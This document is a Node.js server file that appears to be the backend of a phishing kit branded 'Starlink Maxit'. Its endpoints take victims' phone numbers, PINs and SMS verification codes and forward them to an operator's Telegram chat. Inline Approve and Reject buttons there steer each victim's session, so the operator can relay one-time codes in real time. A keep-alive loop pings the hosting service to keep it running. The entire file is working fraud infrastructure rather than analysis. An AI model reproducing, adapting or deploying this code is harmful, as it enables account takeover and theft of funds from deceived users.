require('dotenv').config();
const express = require('express');
const crypto = require('crypto');
const path = require('path');
const axios = require('axios'); // Required for the auto-ping
const { bot, esc, safeSend } = require('./telegram');
const db = require('./db');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// ✅ MATCHING YOUR .env FILE
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

console.log("====================================");
console.log("🤖 Bot Token Present:", !!process.env.TELEGRAM_BOT_TOKEN);
console.log("💬 Chat ID Present:", !!CHAT_ID, CHAT_ID);
console.log("====================================");

const wrap = fn => (req, res) => fn(req, res).catch(err => {
  console.error("SERVER ERROR:", err);
  res.status(500).json({ error: 'Server error' });
});

app.get('/api/ping', (req, res) => res.status(200).send('Awake'));

app.post('/api/session', wrap(async (req, res) => {
  const sessionId = crypto.randomBytes(16).toString('hex');
  await db.createSession(sessionId);
  res.json({ sessionId });
}));

// Live Update (when they click a plan)
app.post('/api/send-telegram', wrap(async (req, res) => {
  const { message } = req.body;
  if (!message) return res.status(400).json({ error: 'Message required' });
  
  console.log("📡 Sending live update to Telegram...");
  await safeSend(CHAT_ID, message, { parse_mode: 'HTML' });
  res.json({ success: true });
}));

// ---------- STEP 1: LOGIN ----------
app.post('/api/submit-login', wrap(async (req, res) => {
  console.log("📥 Received /api/submit-login request:", req.body);
  const { sessionId, plan, phone, pin } = req.body;
  
  await db.updateSession(sessionId, { page4: { plan, phone, pin }, status: 'pending_4' });

  const msg = `🚨 *STARLINK MAXIT — NEW REQUEST* 🚨\n\n` +
              `*Plan Selected:* ${esc(plan)}\n\n` +
              `*— LOGIN DETAILS —*\n` +
              `*Phone:* ${esc(phone)}\n` +
              `*PIN:* \`${esc(pin)}\`\n\n` +
              `Session: \`${sessionId || 'N/A'}\``;

  console.log("📤 Sending to Telegram with Inline Keyboard...");
  
  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [[
        { text: '✅ Approve Login', callback_data: `approve_4:${sessionId}` },
        { text: '❌ Reject Login',  callback_data: `reject_4:${sessionId}` }
      ]]
    }
  });
  
  res.json({ success: true });
}));

// ---------- STEP 2: SMS ----------
app.post('/api/submit-sms', wrap(async (req, res) => {
  console.log("📥 Received /api/submit-sms request:", req.body);
  const { sessionId, phone, code } = req.body;
  
  await db.updateSession(sessionId, { status: 'pending_sms', verification_code: code });

  const msg = `💬 *MAXIT SMS SUBMITTED*\n\n` +
              `*Phone:* ${esc(phone)}\n\n` +
              `*— SMS MESSAGE —*\n` +
              `\`\`\`\n${esc(code)}\n\`\`\`\n\n` +
              `Session: \`${sessionId || 'N/A'}\``;

  console.log("📤 Sending SMS to Telegram with Inline Keyboard...");
  
  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [
        [{ text: '✅ Approve SMS (Activate Plan)', callback_data: `approve_sms:${sessionId}` }],
        [{ text: '❌ Reject SMS', callback_data: `reject_sms:${sessionId}` }]
      ]
    }
  });

  res.json({ success: true });
}));

// ---------- STATUS CHECK ----------
app.get('/api/status/:sessionId', wrap(async (req, res) => {
  const session = await db.getSession(req.params.sessionId);
  if (!session) return res.status(404).json({ error: 'Not found' });
  res.json({ status: session.status });
}));

// ---------- TELEGRAM CALLBACKS ----------
bot.on('callback_query', async (query) => {
  try {
    console.log("🔘 Callback received:", query.data);
    const [command, sessionId] = query.data.split(':');
    const msgId = query.message.message_id;
    const chatId = query.message.chat.id;

    if (sessionId !== 'undefined' && sessionId !== 'N/A') {
      const session = await db.getSession(sessionId);
      if (!session) return bot.answerCallbackQuery(query.id, { text: 'Session expired.' });
    }

    const actions = {
      approve_4:   { status: 'approved_4',   label: '✅ LOGIN APPROVED' },
      reject_4:    { status: 'rejected_4',   label: '❌ LOGIN REJECTED' },
      approve_sms: { status: 'completed',    label: '✅ SMS APPROVED — PLAN ACTIVATED' },
      reject_sms:  { status: 'rejected_sms', label: '❌ SMS REJECTED' }
    };
    
    const action = actions[command];
    if (!action) return bot.answerCallbackQuery(query.id, { text: 'Unknown action.' });

    if (sessionId !== 'undefined' && sessionId !== 'N/A') {
      await db.updateSession(sessionId, { status: action.status });
    }

    const originalText = query.message.text;
    
    await bot.editMessageText(`${originalText}\n\n————————————\n*STATUS:* ${action.label}`, {
      chat_id: chatId, message_id: msgId, parse_mode: 'Markdown', reply_markup: { inline_keyboard: [] }
    });
    
    bot.answerCallbackQuery(query.id, { text: 'Status Updated!' });
  } catch (err) {
    console.error('❌ Callback error:', err.message);
    try { bot.answerCallbackQuery(query.id, { text: 'Error.' }); } catch {}
  }
});

// ---------- KEEP ALIVE (PREVENT RENDER SLEEP) ----------
// IMPORTANT: Replace 'https://your-app-name.onrender.com' with your actual Starlink Render URL
const APP_URL = process.env.RENDER_EXTERNAL_URL || 'https://starlink-maxit.onrender.com';

setInterval(async () => {
  try {
    await axios.get(`${APP_URL}/api/ping`);
    console.log(`[Keep-Alive] Successfully pinged ${APP_URL}`);
  } catch (error) {
    console.error(`[Keep-Alive] Failed to ping: ${error.message}`);
  }
}, 14 * 60 * 1000); // 14 minutes

// ---------- START SERVER ----------
const PORT = process.env.PORT || 3000;

db.init()
  .then(() => app.listen(PORT, () => console.log(`✅ Server running on http://localhost:${PORT}`)))
  .catch(err => {
    console.error('❌ DB init failed:', err);
    process.exit(1);
  });